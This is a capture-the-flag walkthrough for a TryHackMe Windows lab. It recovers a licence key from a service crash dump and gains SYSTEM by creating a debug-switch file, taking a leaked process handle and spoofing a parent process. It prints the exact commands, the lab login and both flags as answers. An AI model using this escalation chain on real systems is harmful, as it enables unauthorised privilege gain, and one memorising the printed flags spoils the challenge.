# **Side Quest 4: Hand-Me-Down**
Room: https://tryhackme.com/room/sq4-hand-me-down-t18

**Author:** xG//05t\
**Date:** December 29, 2026\
**Event:** Advent of Cyber 2026 Side Quests (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All work took place against the single isolated lab host the room provides, `TBL-JUMP-01` (`10.64.132.75`), reached over RDP from a Kali attack box with the recovered account `testuser` / `Timberline2026!`.

> **Note:** Scope is `TBL-JUMP-01` only. There is no admin credential and no other host on the network. Two flags, user and root, both in `THM{...}` format, with no questions in between.

# **The Story**

Cypher Creek spent five years living around things that went wrong and learning not to ask. Now the town is asking again, and it is working back through everything the outside contractor touched before his contract lapsed. `TBL-JUMP-01` was one of his demo jumpboxes, running a pilot of his own device-health monitoring agent. It went to the top of the review list on day one, because the local Administrator password no longer works and nobody at the District changed it.

Sheriff Hashley hands over the one thing the review team recovered: a plain, non-admin login. The box is off the network, the contractor is gone, and the question is simple. Is the agent just messy work from someone who never expected a check, or something worse. The answer is the second one. He built a SYSTEM service with an undocumented back door, gated behind a single file that any local user can create, and he left the crash dump and the debug symbols on disk that explain exactly how it works.

# **Summary**

`testuser` is an ordinary user at medium integrity with no useful privileges. The monitoring product is split in two: a tray app, `TimberlineHealthTray.exe`, that runs in the user session, and a SYSTEM service, `TimberlineDHS`, hosted by `svchost.exe -k TimberlineGroup` and backed by `core\TimberlineHealthCore.dll` in a folder `testuser` cannot read. The contractor left a full-memory crash dump of the service, plus `TimberlineHealthCore.pdb` and a second symbol file `TimberlineHealthExt.pdb` for a module the service config never mentions. The service reads a `LicenceKey=` value out of a locked config file and stores it in its own process environment as `TDHA_LICENCE_KEY`. It wipes the stack copies but not the environment copy, so `!peb` on the dump recovers the licence key, which is the user flag. Reversing `TimberlineHealthCore.dll` shows a debug switch, `IsDebugLoggingEnabled`, that checks only whether `logs\TDHADEBUG.log` opens, with no check on owner or contents, and the `logs` folder grants ordinary users write access. Creating that file makes the SYSTEM service relaunch the tray in support mode and load `TimberlineHealthExt.dll`, which opens the service itself with `PROCESS_ALL_ACCESS` and leaves the handle sitting in the user-session tray. Duplicating that handle out of the tray and naming the SYSTEM service as the parent of a new process (parent process spoofing) yields a child that inherits the SYSTEM token. That child reads the root flag.

| Question | Flag |
|---|---|
| Q1: What is the monitoring agent's licence key? | `THM{cr4sh_dump5_n3v3r_f0rg3t}` |
| Q2: What is the root flag? | `THM{4_d00r_k3pt_0p3n_f0r_y}` |

# **Attack Chain**

```
testuser (RDP, medium integrity, no privileges)
      |
      v
Enumerate services              TimberlineDHS -> svchost -k TimberlineGroup
                                -> core\TimberlineHealthCore.dll  (LocalSystem)
      |
      v
Collect leftovers               full-memory crash dump + TimberlineHealthCore.pdb
                                + TimberlineHealthExt.pdb
      |
      v
!peb on the dump                TDHA_LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}   [USER]
      |
      v
Read IsDebugLoggingEnabled      checks only that logs\TDHADEBUG.log opens;
                                Users hold write (RX,WD) on that folder
      |
      v
type nul > TDHADEBUG.log        service relaunches tray in support mode,
                                loads TimberlineHealthExt.dll
      |
      v
Ext leaks a handle              PROCESS_ALL_ACCESS handle to the SYSTEM service
                                (PID 2356) left in the user-session tray
      |
      v
spawn.exe (PPID spoof)          DuplicateHandle out of tray ->
                                CreateProcess parent=2356 -> child runs as SYSTEM
      |
      v
Read Administrator flag.txt     THM{4_d00r_k3pt_0p3n_f0r_y}   [ROOT]
```

# **1. Recon**

A port scan shows almost no surface. Only SSH and RDP answer:

```bash
rustscan -a 10.64.132.75 --ulimit 5000 -- -Pn -n -sV -sC
```

```
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=TBL-JUMP-01
|   Product_Version: 10.0.17763
```

The certificate and NTLM info name the host `TBL-JUMP-01` with the same value for the domain and computer name, so this is a standalone box using local accounts. Build `10.0.17763` is Windows Server 2019. SSH offers only `publickey,keyboard-interactive`, so `testuser` cannot use it, and all work goes over RDP with Remmina. A shared folder in the RDP session mounts on the box as `\\tsclient\<name>` and moves files back to Kali.

The recovered token is weak:

```
tbl-jump-01\testuser  S-1-5-21-...-1009   Medium Mandatory Level
Groups:     BUILTIN\Users, BUILTIN\Remote Desktop Users
Privileges: SeChangeNotifyPrivilege, SeIncreaseWorkingSetPrivilege
Description: Test account for health pilot
```

No `SeImpersonatePrivilege`, no `SeDebugPrivilege`, no admin group. There is no token-abuse shortcut from this account, so the path up has to go through something that is already privileged and accepts input from a normal user. The built-in `Administrator` password was last set on 11/20/2026, during the build window for this box, and the value the District held no longer works, so there is no admin login to fall back on. The way up is the contractor's agent.

# **2. Finding the Agent**

Processes in the session show the product front end and its parent:

```
TimberlineHealthTray  PID 1924  C:\Program Files\Timberline Systems\Device Health\TimberlineHealthTray.exe
    ParentProcessId   2356
```

The parent is a service. Enumerating services for the vendor name finds it:

```powershell
Get-CimInstance Win32_Service | ? { "$($_.Name) $($_.PathName)" -match 'timberline' } | fl
```

```
Name      : TimberlineDHS
DisplayName : Timberline Device Health Service
State     : Running
StartName : LocalSystem
PathName  : C:\Windows\System32\svchost.exe -k TimberlineGroup
```

```
HKLM\...\Services\TimberlineDHS\Parameters
    ServiceDll  C:\Program Files\Timberline Systems\Device Health\core\TimberlineHealthCore.dll
```

So the product is a shared-service DLL running as `LocalSystem` inside `svchost`, with a tray front end running as `testuser`. The `core` folder that holds the DLL denies listing to `Users`, so the binary cannot be read directly. The tray binary can be read, but `Users` cannot write to its folder, so there is no simple file swap.

# **3. What Was Left Behind**

The sheriff's hint says things get left behind. They do. Three locations matter:

```
C:\Temp\
    TDHA 1.0.0 release notes.txt
    TDHA install checklist - TBL-JUMP-01.txt
    TDHA troubleshooting - draft.txt
    pilot jumpboxes.csv
C:\symCache\
    TimberlineHealthCore.pdb      (service symbols)
    TimberlineHealthExt.pdb       (a second module, not named in the service config)
C:\ProgramData\Timberline Systems\Device Health\crashdumps\
    svchost.exe.4392.dmp          (26 MB)
```

The `logs` folder here is worth noting for later. Its ACL grants ordinary users write:

```
C:\ProgramData\Timberline Systems\Device Health\logs   BUILTIN\Users:(RX,WD)
```

The troubleshooting draft explains the crash dump and a debug mode. When the agent errors it restarts and Windows keeps a crash dump. Debug mode is a "support extension" that an engineer turns on by placing a "debug switch", after which the agent relaunches the tray in support mode so the engineer can work from the user session. The word "places" is doing a lot of work. It is not a menu option.

Copy the dump and both PDBs back over the RDP share. The dump is a full-memory dump (`file` reports type `0x21826`), so the whole service address space, its environment, and its loaded modules are all present. `cdb.exe` from Debugging Tools for Windows is on the box, and the matching OS symbols are already cached in `C:\symCache`.

# **4. The User Flag: the Licence Key in the Dump**

Loading the dump and listing the service DLL's own functions points straight at config handling:

```
cdb -z svchost.exe.4392.dmp -y srv*C:\symCache -c ".reload /f; x timberlinehealthcore!*; q"
```

```
LoadAgentConfig  IsDebugLoggingEnabled  EnableDebugLogging  ResolveExtDllPath
LaunchTrayAsUser  GatherSessionAssetInfo  ServiceMain  RunWorker
imports: CreateProcessAsUserW  WTSQueryUserToken  CreateEnvironmentBlock
```

`LoadAgentConfig` opens the config file that `testuser` cannot read, `config\agent.conf`, with `CreateFileW(GENERIC_READ)`, reads it in a loop, skips a UTF-8 BOM, and walks each line. When a line begins with `LicenceKey=` it converts the value with `MultiByteToWideChar` and calls `SetEnvironmentVariableW` with the name `TDHA_LICENCE_KEY`. The two stack buffers it used are then cleared with `RtlSecureZeroMemory`. The author wiped the working copies and missed the one he created in the process environment.

A full-memory dump keeps the environment block. `!peb` prints it:

```
cdb -z svchost.exe.4392.dmp -y srv*C:\symCache -c "!peb; q"
```

```
    CommandLine:  'C:\Windows\System32\svchost.exe -k TimberlineGroup -s TimberlineDHS'
    Environment:  ...
        TDHA_LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}
        USERNAME=TBL-JUMP-01$
```

`USERNAME=TBL-JUMP-01$` confirms this is the SYSTEM service's own environment.

**Q1:** What is the monitoring agent's licence key? `THM{cr4sh_dump5_n3v3r_f0rg3t}`

As a side note, the dump was created by a stack-cookie fast-fail in `GatherSessionAssetInfo`. That function reads a `TDHA_ASSET_TAG` value from the logged-on user's environment and copies it without a length check, which an ordinary user can overflow to crash the SYSTEM service. The `/GS` cookie stops it at a crash, so it is a denial of service only, not needed for either flag, but it is what produced the dump that gave up the licence key.

# **5. The Debug Switch**

`IsDebugLoggingEnabled` is tiny. It calls `CreateFileW` on one fixed path with `GENERIC_READ` and `OPEN_EXISTING`, and if the handle is valid it closes it and returns 1. It never reads the contents, checks the owner, or validates anything:

```
IsDebugLoggingEnabled:
    CreateFileW( L"C:\\ProgramData\\Timberline Systems\\Device Health\\logs\\TDHADEBUG.log",
                 GENERIC_READ, ..., OPEN_EXISTING )
    valid handle ? CloseHandle + return 1 : return 0
```

`EnableDebugLogging` runs when that returns 1: it resolves the path to `TimberlineHealthExt.dll` with `ResolveExtDllPath`, `LoadLibraryW`s it, resolves `ExtStartSession` with `GetProcAddress`, and calls it. So the entire gate between a normal user and the "support extension" is the existence of one file, in a folder where `Users` already hold write access (`RX,WD` from section 3).

Create it:

```powershell
New-Item 'C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log' -ItemType File
```

Within a few seconds the SYSTEM service notices the file, relaunches the tray in support mode (the tray icon changes from blue to red), and the new tray process loads `TimberlineHealthExt.dll`.

# **6. The Leaked Handle**

`TimberlineHealthExt.pdb` lists a very small import set for a module that is supposed to be about logging. There is no `CreateFile` or `WriteFile` anywhere in it. What it does import is telling:

```
ExtStartSession   OpenProcess   GetCurrentProcessId   SetHandleInformation
CreateEnvironmentBlock   CreateProcessAsUserW   TerminateProcess   CloseHandle
```

No account or password APIs, which rules out the password change as this module's doing. What it has is the toolkit for opening a process and launching something in the user session with an inheritable handle. Enumerating the live support-mode tray's handles confirms the result. A non-invasive `cdb` attach lists them and detaches without killing the process:

```
cdb -pv -p <TRAY_PID> -c "!handle 0 f Process; !handle 0 f Thread; !handle 0 f Token; qd"
```

```
Handle 2cc
  Type          Process
  GrantedAccess 0x1fffff: ... Terminate,CreateThread,VMOp,VMRead,VMWrite,
                              DupHandle,CreateProcess,...
  Process Id    2356
  Parent Process 612
```

The tray, which runs as `testuser`, is holding a `PROCESS_ALL_ACCESS` handle to PID 2356, the SYSTEM service. SYSTEM opened the service and left the handle in a process the user owns. Windows checks access when a handle is opened, not each time it is used, so that check is already passed. The handle is the whole vulnerability.

# **7. Root: Parent Process Spoofing**

A new process inherits its parent's primary token. `CreateProcessW` accepts a `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` attribute that names any process the caller has a suitable handle to as the parent. Naming PID 2356 as the parent produces a child that runs as SYSTEM. The `PROCESS_CREATE_PROCESS` right in the leaked handle (`0x1fffff` includes it) is exactly what this needs, and this route never touches the service's memory, so it does not risk crashing the service or tripping Defender the way thread injection would.

`spawn.exe` (`spawn.c` in `solve/`) does three things: open the tray with `PROCESS_DUP_HANDLE`, `DuplicateHandle` the service handle out of the tray into itself, then `CreateProcessW` with the duplicated handle set as the parent.

```bash
# on Kali
x86_64-w64-mingw32-gcc -municode -O2 -o spawn.exe spawn.c
```

The spawned child is in session 0 and has no visible desktop, so it writes its output to `C:\Users\Public`, which `testuser` can read. `read-flags.bat` holds the SYSTEM-side commands. On the box, with the support-mode tray PID and the leaked handle value from section 6:

```
spawn.exe 6356 2cc "cmd.exe /c C:\Users\Public\read-flags.bat"
```

```
handle points to PID 2356
spawned PID 4828 as child of 2356
```

```powershell
type C:\Users\Public\out.txt
nt authority\system
```

The child runs as SYSTEM. The root flag is on the Administrator desktop, named `flag.txt` rather than `root.txt`, which a name-based search misses but a content search for the flag marker finds:

```
spawn.exe 6356 2cc "cmd.exe /c type \"C:\Users\Administrator\Desktop\flag.txt\" > C:\Users\Public\flag.txt 2>&1"
```

```powershell
type C:\Users\Public\flag.txt
THM{4_d00r_k3pt_0p3n_f0r_y}
```

**Q2:** What is the root flag? `THM{4_d00r_k3pt_0p3n_f0r_y}`

# **8. Command Reference**

| Phase | Command | Purpose |
|---|---|---|
| Recon | `rustscan -a 10.64.132.75 -- -Pn -sV -sC` | Find the surface: only 22 and 3389 |
| Triage | `Get-CimInstance Win32_Service \| ? PathName -match 'timberline'` | Locate `TimberlineDHS` and its `ServiceDll` |
| Triage | `icacls "...\Device Health\logs"` | Confirm `Users:(RX,WD)` on the logs folder |
| Loot | copy dump + `TimberlineHealthCore.pdb` + `TimberlineHealthExt.pdb` over `\\tsclient` | Offline reversing material |
| User | `cdb -z ...dmp -y srv*C:\symCache -c "!peb; q"` | Read `TDHA_LICENCE_KEY` from the service environment |
| RE | `cdb ... -c "x timberlinehealthcore!*; uf timberlinehealthcore!IsDebugLoggingEnabled"` | Find the open-only debug switch |
| Trigger | `New-Item '...\logs\TDHADEBUG.log' -ItemType File` | Flip support mode, load `TimberlineHealthExt.dll` |
| Confirm | `cdb -pv -p <trayPID> -c "!handle 0 f Process; qd"` | See the `0x1fffff` handle to PID 2356 |
| Root | `spawn.exe <trayPID> <handleHex> "cmd.exe /c read-flags.bat"` | PPID-spoof a SYSTEM child, read `flag.txt` |

# **Epilogue**

The contractor's answer to the sheriff is not messy work. It is a deliberate back door with a cover story. The "support extension" is documented in his own troubleshooting notes as a debug feature an engineer turns on, and the switch is nothing more than the presence of a file in a folder he left writable to every user on the box. Flip it and the SYSTEM service hands a full-access handle to itself into a process the user owns, and a standard parent-process-spoof turns that handle into a SYSTEM shell. The licence key fell out of a crash dump he left behind, with the symbols next to it. The root flag says it plainly: a door kept open for you.
